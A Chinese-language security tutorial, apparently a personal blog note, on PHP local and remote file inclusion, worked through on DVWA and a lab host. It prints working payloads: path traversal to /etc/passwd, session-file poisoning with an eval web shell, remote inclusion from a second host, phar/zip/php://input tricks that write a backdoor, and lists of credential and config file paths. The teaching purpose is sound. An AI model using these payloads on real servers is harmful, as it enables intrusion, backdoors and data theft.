---
id: 1314
title: 文件包含
date: 2026-01-12
tags: [漏洞原理, 文件包含, 2026]
status: published
author: K4
cover: null
---

## 一. 漏洞产生原理

- 文件包含漏洞（File Inclusion）是一种最常见的依赖于脚本运行而影响 Web 应用程序的漏洞。当应用程序使用攻击者控制的变量建立一个可执行代码的路径，允许攻击者控制在运行时执行哪个文件时，就会导致文件包含漏洞。
- 程序开发人员通常会把可重复使用的函数写入单个文件中，在使用这些函数时，程序开发人员直接调用此文件，而无需再次编写函数，这种调用文件的过程一般被称为文件包含。此外，程序开发人员都希望代码更加灵活，所以通常会将被包含的文件设置为变量，用来进行动态调用。但正是由于这种灵活性，从而导致客户端可以调用一个恶意文件，导致文件包含漏洞。

 ### 1.1 文件包含漏洞分为本地文件包含漏洞和远程文件包含漏洞：

 - 远程文件包含（RFI，Remote File Inclusion）: 当 Web 应用程序下载并执行远程文件时，会导致远程文件包含，这些远程文件通常以 HTTP 或 FTP URI 的形式获取，作为Web 应用程序的用户提供的参数。
 - 本地文件包含（LFI，Local File Inclusion）：本地文件包含类似于远程文件包含，本地文件包含仅能包括本地文件，即当前服务器上的文件以供执行。

### 1.2 文件包含漏洞的危害

- Web 服务器的文件被外界浏览而导致信息泄漏。
 - 脚本被任意执行所造成的影响。典型的影响如下：
   - 篡改网站。
   - 执行非法操作。
   - 攻击其他网站（垫脚石）。

## 二. 漏洞利用

 ### 2.1 文件包含漏洞的利用（low）

远程文件包含漏洞
打开`low`安全级别的文件包含页面`File Inclusion`。
当我们点击`file1.php`时，对应的`URL`的`page`的值变为`file1.php`，同时Web应用执行`file1.php`文件的源代码；
当我们点击`file2.php`时，对应的`URL`的`page`的值变为`file2.php`，同时Web应用执行`file2.php`文件的源代码；
当我们点击`file3.php`时，对应的`URL`的`page`的值变为`file3.php`，同时Web应用执行`file3.php`文件的源代码。
由此可知，当我们在目标`URL`的`page`值后添加某个存在的文件名时，Web应用程序会相应的包含此文件。同时，Web应用程序会根据其文件的内容是否符合`PHP`语法格式，判断执行此文件源代码还是直接显示文件源代码。

利用payload
使用payload为：../../../../../../../../../../../../../../../../etc/passwd

源码分析
点击页面右下角的`View Source`，即显示`low`安全等级的文件包含的源码：


Web应用程序定义了一个变量`page` ，将用户输入的值作为`page`变量的值，同时将其赋值给`file`变量。最后，Web应用程序通过对`file`变量的引用来实现文件的包含功能。

从源码我们可以看到，`low`安全等级的Web应用程序没有对输入的`page`变量的值执行任何过滤措施，如果我们输入那些系统不希望用户看见任何信息的文件的文件名，并赋值给`page`变量。那么Web应用程序就会产生文件包含漏洞，系统的敏感信息就会被泄露。


### 2.2 文件包含漏洞的利用（medium）

点击页面右下角的`View Source`，即显示`medium`安全等级的文件包含的源码：Web应用程序使用`str_replace()`函数对关键字`http://`、`https://` 、`../` 、`..\`执行了过滤操作，只要用户传递给`page`变量的文件名中出现上述四个关键字，皆以空代替。
这样，Web应用程序保证了用户既无法使用`http://`、`http:\\`来利用远程文件包含漏洞，也无法使用`../` 、`..\`来利用本地文件包含漏洞。


如果我们不使用`../`与`..\`这两个关键词，而是直接访问根目录下的用户信息文件`/etc/passwd` 。由于Web应用程序并没有对根目录`/`执行过滤，所以系统不能过滤我们输入的payload，那么Web应用程序将成功包含文件`/etc/passwd`，并直接暴露其源代码。
即我们构造的payload成功的绕过了Web应用程序的防御机制。

### 2.3 文件包含漏洞的利用（high）

查看源码：

`fnmatch()` 函数的作用是根据指定的模式来匹配文件名或字符串。
语法为：`fnmatch(pattern,string,flags)`
各个参数解释如下：

- `pattern`	必需。规定要检索的模式。
- `string`  必需。规定要检查的字符串或文件。
- `flags `    可选。
  如果用户输入的文件名不是`include.php`或者以`file`开头的文件名，那么Web应用程序直接退出。
  所以`high`安全等级是`medium`安全等级的扩展，在`medium`安全等级的基础上，进一步加强了文件包含漏洞的防御。
  对`high`安全等级而言，在`medium`安全等级的文件包含漏洞利用失败的技术皆无法在`high`安全等级下成功执行。

payload`为：`file1.php../../../../../../../../../../../../../../../../etc/passwd
我们就能成功看到系统用户敏感信息。

## 三. 漏洞分类(细分)

### 1.PHP中文件包含函数有以下四种：

    require()
    
    require_once()
    
    include()
    
    include_once()

include和require区别主要是，include在包含的过程中如果出现错误，会抛出一个警告，程序继续正常运行；而require函数出现错误的时候，会直接报错并退出程序的执行。

而include_once()，require_once()这两个函数，与前两个的不同之处在于这两个函数只包含一次，适用于在脚本执行期间同一个文件有可能被包括超过一次的情况下，你想确保它只被包括一次以避免函数重定义，变量重新赋值等问题。

1.简单利用
测试代码：

```
<?php
    $filename  = $_GET['filename'];
    include($filename);
?>
```

测试结果：

通过目录遍历漏洞可以获取到系统中其他文件的内容

### 2.session文件包含漏洞

#### 利用条件：

session的存储位置可以获取。

通过phpinfo的信息可以获取到session的存储位置。

通过phpinfo的信息，获取到session.save_path为/var/lib/php/session：

session中的内容可以被控制，传入恶意代码。
示例：

```
<?php
session_start();
$ctfs=$_GET['ctfs'];
$_SESSION["username"]=$ctfs;
?>
```

#### 漏洞分析

此php会将获取到的GET型ctfs变量的值存入到session中。

当访问http://10.1.50.233/file/2.php?ctfs=ctfs 后，会在/var/lib/php/session目录下存储session的值。

session的文件名为sess_+sessionid，sessionid可以通过开发者模式获取。

所以session的文件名为sess_3rfnkp4hmelcok62annp3rvf16。

到服务器的/var/lib/php/session目录下查看果然存在此文件，内容为：

#### 漏洞利用

通过上面的分析，可以知道ctfs传入的值会存储到session文件中，如果存在本地文件包含漏洞，就可以通过ctfs写入恶意代码到session文件中，然后通过文件包含漏洞执行此恶意代码getshell。
当访问http://10.1.50.233/file/2.php?ctfs=%3C?php%20phpinfo();?%3E后，会在/var/lib/php/session目录下存储session的值。

攻击者通过phpinfo()信息泄露或者猜测能获取到session存放的位置，文件名称通过开发者模式可获取到，然后通过文件包含的漏洞解析恶意代码getshell。
http://10.1.50.233/file/1.php?filename=/var/lib/php/session/sess_3rfnkp4hmelcok62annp3rvf16

#### 同理写入shell

http://10.1.50.233/file/2.php?ctfs=%3C?php%20@eval($_POST[%27shell%27]);?%3E

过文件包含的漏洞解析恶意代码
http://10.1.50.233/file/1.php?filename=/var/lib/php/session/sess_3rfnkp4hmelcok62annp3rvf16

使用cknife连接shell

### 3.远程文件包含

PHP的配置文件allow_url_fopen和allow_url_include设置为ON，include/require等包含函数可以加载远程文件，如果远程文件没经过严格的过滤，导致了执行恶意文件的代码，这就是远程文件包含漏洞。

/etc/php-ini 配置文件所在位置

```
    allow_url_fopen = On（是否允许打开远程文件）

    allow_url_include = On（是否允许include/require远程文件）
```

#### 3.1无限制远程文件包含漏洞

测试代码：

```
<?php
    $filename  = $_GET['filename'];
    include($filename);
?>

```

通过远程文件包含漏洞，包含php.txt可以解析。

http://10.1.50.233/file/1.php?filename=http://172.16.10.15:8000/php.txt



#### 3.2 有限制远程文件包含漏洞绕过

测试代码：

```
<?php include($_GET['filename'] . ".html"); ?>
```

代码中多添加了html后缀，导致远程包含的文件也会多一个html后缀。

- a.问号绕过
  http://10.1.50.233/file/4.php?filename=http://172.16.10.15:8000/info.txt?
  

- b.#号绕过
  http://10.1.50.233/file/4.php?filename=http://172.16.10.15:8000/info.txt%23
  

PHP 带有很多内置 URL 风格的封装协议，可用于类似 fopen()、 copy()、 file_exists() 和 filesize() 的文件系统
函数。 除了这些封装协议，还能通过 stream_wrapper_register() 来注册自定义的封装协议。


### 4. PHP伪协议

#### 4.1 php:// 输入输出流

PHP 提供了一些杂项输入/输出（IO）流，允许访问 PHP 的输入输出流、标准输入输出和错误描述符， 内存中、磁盘备份的临时文件流以及可以操作其他读取写入文件资源的过滤器。
php://filter（本地磁盘文件进行读取）

元封装器，设计用于”数据流打开”时的”筛选过滤”应用，对本地磁盘文件进行读写。

用法：
http://10.1.50.233/file/1.php?filename=php://filter/read=convert.base64-encode/resource=1.php

条件：只是读取，需要开启 allow_url_fopen，不需要开启 allow_url_include；


同理可读config.inc.php等配置文件

http://10.1.50.233/file/1.php?filename=php://filter/read=convert.base64-encode/resource=/var/www/dvwa/config/config.inc.php

#### 4.2 phar://伪协议

这个参数是就是php解压缩包的一个函数，不管后缀是什么，都会当做压缩包来解压。

用法：?file=phar://压缩包/内部文件 phar://xxx.png/shell.php 注意： PHP > =5.3.0 压缩包需要是zip协议压缩，rar不行，将木马文件压缩后，改为其他任意格式的文件都可以正常使用。 
步骤： 写一个info.php，然后用zip协议压缩为info.zip，然后将后缀改为png等其他格式,然后传入服务器。

测试代码：

```
<?php
    $filename  = $_GET['filename'];
    include($filename);
?>
```

http://10.1.50.233/file/1.php?filename=phar://info.png/info.php

写入shell:  写一个一句话木马文件shell.php，然后用zip协议压缩为shell.zip，然后将后缀改为png等其他格式,然后传入服务器。

利用payload
http://10.1.50.233/file/1.php?filename=phar://shell.png/shell.php
语句包含该shell

使用Cknife连接该shell
写入shell:  写一个一句话木马文件shell.php，然后用zip协议压缩为shell.zip，然后将后缀改为png等其他格式,然后传入服务器。
成功get shell

#### 4.3 zip://伪协议

zip伪协议和phar协议类似，但是用法不一样。

用法：?file=zip://[压缩文件绝对路径]#[压缩文件内的子文件名] zip://xxx.png#shell.php。

条件： PHP > =5.3.0，注意在windows下测试要5.3.0<PHP<5.4 才可以 linux下PHP > =5.3.0  #在浏览器中要编码为%23，否则浏览器默认不会传输特殊字符。

http://10.1.50.233/file/1.php?filename=zip://info.png%23info.php


同phar 即可shell

#### 4.4 php://input

可以访问请求的原始数据的只读流。即可以直接读取到POST上没有经过解析的原始数据。 enctype=”multipart/form-data” 的时候 php://input 是无效的。

用法：?file=php://input 数据利用POST传过去。

写入木马
测试代码：

```
<?php
    $filename  = $_GET['filename'];
    include($filename);
?>
```

条件：php配置文件中需同时开启 allow_url_fopen 和 allow_url_include（PHP < 5.3.0）,就可以造成任意代码执行，在这可以理解成远程文件包含漏洞（RFI），即POST过去PHP代码，即可执行。

如果POST的数据是执行写入一句话木马的PHP代码，就会在当前目录下写入一个木马。

```
<?PHP fputs(fopen('hello.php','w'),'<?php @eval($_POST[cool])?>');?>
```

命令执行
条件：php配置文件中需同时开启 allow_url_fopen 和 allow_url_include（PHP < 5.30）,就可以造成任意代码执行，在这可以理解成远程文件包含漏洞（RFI），即POST过去PHP代码，即可执行；

```
<?php system(`whoami`) ?>
```

### 系统中的敏感路径

5、常见的敏感路径：
1 Windows
C:\boot.ini //查看系统版本
C:\windows\system32\inetsrv\MetaBase.xml //IIS 配置文件
C:\windows\repair\sam //存储 windows 系统初次安装的密码
C:\Program Files\mysql\my.ini //mysql 配置
C:\Program Files\mysql\data\mysql\user.MYD //Mysql root
C:\windows\php.ini //php 配置信息
C:\windows\my.ini //mysql 配置文件

2 UNIX/Linux
/etc/passwd
/usr/local/app/apache2/conf/httpd.conf //apache2 默认配置文件
/usr/local/app/apache2/conf/extra/httpd-vhosts.conf //虚拟网站设置
/usr/local/app/php5/lib/php.ini //PHP 相关配置
/etc/httpd/conf/httpd.conf //apache
/etc/php5/apache2/php.ini //ubuntu 系统的默认路径

日志默认路径
(1) apache+Linux 日志默认路径
/etc/httpd/logs/access_log
或者
/var/log/httpd/access_log

(2) apache+win2003 日志默认路径
D:\xampp\apache\logs\access.log
D:\xampp\apache\logs\error.log

(3) IIS6.0+win2003 默认日志文件
C:\WINDOWS\system32\Logfiles

(4) IIS7.0+win2003 默认日志文件
%SystemDrive%\inetpub\logs\LogFiles

(5) nginx 日志文件
日志文件在用户安装目录 logs 目录下
以我的安装路径为例/usr/local/nginx,
那我的日志目录就是在/usr/local/nginx/logs里
web 中间件默认配置
(1) apache+linux 默认配置文件
/etc/httpd/conf/httpd.conf
或者
index.php?page=/etc/init.d/httpd
(2) IIS6.0+win2003 配置文件
C:/Windows/system32/inetsrv/metabase.xml
(3) IIS7.0+WIN 配置文件
C:\Windows\System32\inetsrv\config\applicationHost.config

原文链接：https://blog.csdn.net/qq_39431542/article/details/88628225

burp自带的路径


## 四. 防御

修复建议
1、严格检查变量是否已经初始化。

2、对所有输入提交可能包含的文件地址，包括服务器本地文件及远程文件，进行严格的检查，参数中不允许出现./和../等目录跳转符。

3、严格检查文件包含函数中的参数是否外界可控。

4、服务器只接受数据 字母和树脂字


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
